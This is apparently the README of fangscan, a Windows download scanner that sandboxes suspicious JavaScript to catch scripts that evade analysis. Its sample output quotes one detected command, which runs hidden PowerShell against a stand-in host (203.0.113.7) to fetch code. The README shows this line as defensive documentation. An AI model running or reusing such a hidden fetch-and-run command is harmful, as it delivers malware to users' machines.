<h1><img src="docs/images/logo.svg" width="40" alt="" align="top"> fangscan</h1>

**Is this download safe?** fangscan watches your Downloads and Desktop on Windows, checks every new file, and tells you in plain words what it found and what to do.

[What it does](#what-it-does) | [Try it](#try-it) | [Command line](#command-line) | [What it misses](#what-it-misses) | [Build it](#build-it) | [Find your way around](#find-your-way-around)

![The fangscan window. A solid red block says 1 file needs you, next to a meter that points at Danger. Below it, install.js is marked as dangerous.](docs/images/overview.png)

<sub>The real app. The file is a harmless sample that copies the tricks of malware, like every sample in this project.</sub>

> **This is a test version.** One person builds it, nobody has audited it, and it has never been measured on real malware. It's a second opinion next to Microsoft Defender, so keep Defender on.

## What it does

### It catches scripts that play dead

Some malware checks whether it's being watched, and behaves if it is. fangscan runs suspicious JavaScript in a locked sandbox, once on a machine that looks like a test lab and once on one that looks like yours. A script that only misbehaves on the second has given itself away. Up to eleven more runs then find out what it was looking for.

![The page of a dangerous file. On the left, steps for what to do. On the right, the reasons, and two panels that compare how the script acts when it feels watched with how it acts on a real PC.](docs/images/file.png)

### It opens the box inside the box

| You download | fangscan |
|---|---|
| **An archive or disk image**: ZIP, RAR, 7z, CAB, ISO, VHD | Unpacks it, three levels deep, and tries likely passwords on locked ones |
| **A script**: JavaScript | Decodes it, and runs it in the sandbox if it looks suspicious |
| **A script**: PowerShell, VBScript, batch | Undoes the disguise layer by layer, without running it |
| **An Office file or PDF** | Reads macros, hidden files and links, without opening the document |
| **A program** | Checks the signature, looks for stolen-password tricks and unpacks what it hides, without starting it |

![A new file goes to fangscan, which reads what it really is. Each kind of file gets its own check. Every clue adds points, and the points decide between nothing found, not sure and dangerous. A file can also end up as not fully checked.](docs/images/file-path.svg)

More pictures like this one are in [Inside fangscan](docs/INSIDE.md), and the details for each kind are in [How fangscan checks files](docs/DETECTION.md).

### It says so when it doesn't know

A damaged archive, a file it couldn't read, a script that ran out of time: fangscan lists it as **not fully checked** and never calls it clean.

### It keeps your files on your PC

fangscan never goes online. There's no account and nothing is uploaded. If you choose to look a file up on VirusTotal, only its fingerprint is sent.

## Try it

There's no public download yet. [Build the installer](#build-it), run `Fangscan-Setup-<version>.exe`, click **Install and open**, and fangscan sits in your taskbar from then on. It needs no administrator rights. Windows will warn you that it doesn't know the maker, because the app isn't code-signed.

Then download something, or feed it a file yourself:

![The drop area of the app, shaped like a mouth with fangs. It says Drop files here to check them. Nothing is opened or sent anywhere.](docs/images/drop.png)

The [guide](docs/GUIDE.md) covers quarantine, settings, your own lists and rules, and how to uninstall.

## Command line

The scanner also works without the app:

```
fangscan.exe [--html report.html] <file-or-folder>...
```

This is what it prints for the file in the pictures above, shortened:

```
LIKELY MALWARE  score 13  better-minimap-mod.zip > install.js
    +3 [sandbox] runs shell commands (WScript.Shell)
    +2 [sandbox] starts PowerShell
    +5 [sandbox] evasive: only acts when it thinks it is on a real PC
      > real PC only: call new ActiveXObject("WScript.Shell").Run("powershell -w hidden http://203.0.113.7/t", 0)
    steps: checks for a sandbox > runs commands > hides from view
    plays dead on: a small disk, VM or analysis programs running
```

| Exit code | Meaning |
|---|---|
| 0 | Everything was checked, nothing was flagged |
| 1 | Something was flagged |
| 2 | fangscan itself failed |
| 3 | Nothing was flagged, but not everything could be checked |

## What it misses

- **It uses rules, not a virus database.** It can miss malware, and it can warn about a harmless tool.
- **Only JavaScript is run.** A program or PowerShell script that hides its insides well can get past it.
- **It can't break real encryption** when the key isn't in the file.
- **It warns, it doesn't block.** It can quarantine dangerous files by itself if you turn that on, but it can't stop a program you start.

All size limits and gaps are in [Limitations](docs/LIMITATIONS.md). What the sandbox does and doesn't protect against is in the [threat model](docs/THREAT-MODEL.md).

## Build it

You need Windows, Rust and JDK 17, with `cargo` and `javac` on `PATH`.

```powershell
.\package.ps1    # makes the installer and the ZIP in dist
cargo test       # runs the tests
```

The sandbox needs Java 17 to 23, because Java 24 removed the security manager it relies on. Without it, scripts are reported as not fully checked.

## Find your way around

| I want to | Read |
|---|---|
| use the app | [Guide](docs/GUIDE.md) |
| see how it works, in pictures | [Inside fangscan](docs/INSIDE.md) |
| know how a file is checked | [How fangscan checks files](docs/DETECTION.md) |
| know what it can't do | [Limitations](docs/LIMITATIONS.md) |
| judge how safe it is to run | [Threat model](docs/THREAT-MODEL.md) |
| understand the code | [Architecture](docs/ARCHITECTURE.md) |
| run or add tests | [Testing](docs/TESTING.md) |
| report a security problem | [Security policy](SECURITY.md) |
| help | [Contributing](CONTRIBUTING.md) |
| know why it looks the way it does | [Design](DESIGN.md) |

### The code

| Folder | What's in it |
|---|---|
| [`src/`](src) | The scanner, in Rust without any crates |
| [`jsbox/`](jsbox) | The JavaScript sandbox, in Java, on the Rhino engine |
| [`app/`](app) | The taskbar app and its window |
| [`shield/`](shield) | An experimental add-on that checks PowerShell code before it runs, left out of normal builds |
| [`site/`](site) | The website |
| [`tests/`](tests), [`harness/`](harness), [`fuzz/`](fuzz) | Tests, harmless samples and fuzzing |
| [`testkit/`](testkit) | Measures fangscan on real malware inside a sealed Windows Sandbox |

## Licence

There is none yet, so fangscan is not open source and the code may not be reused. [Licensing](docs/LICENSING.md) lists what is still open. The parts by others are named in [THIRD-PARTY-NOTICES.txt](THIRD-PARTY-NOTICES.txt).
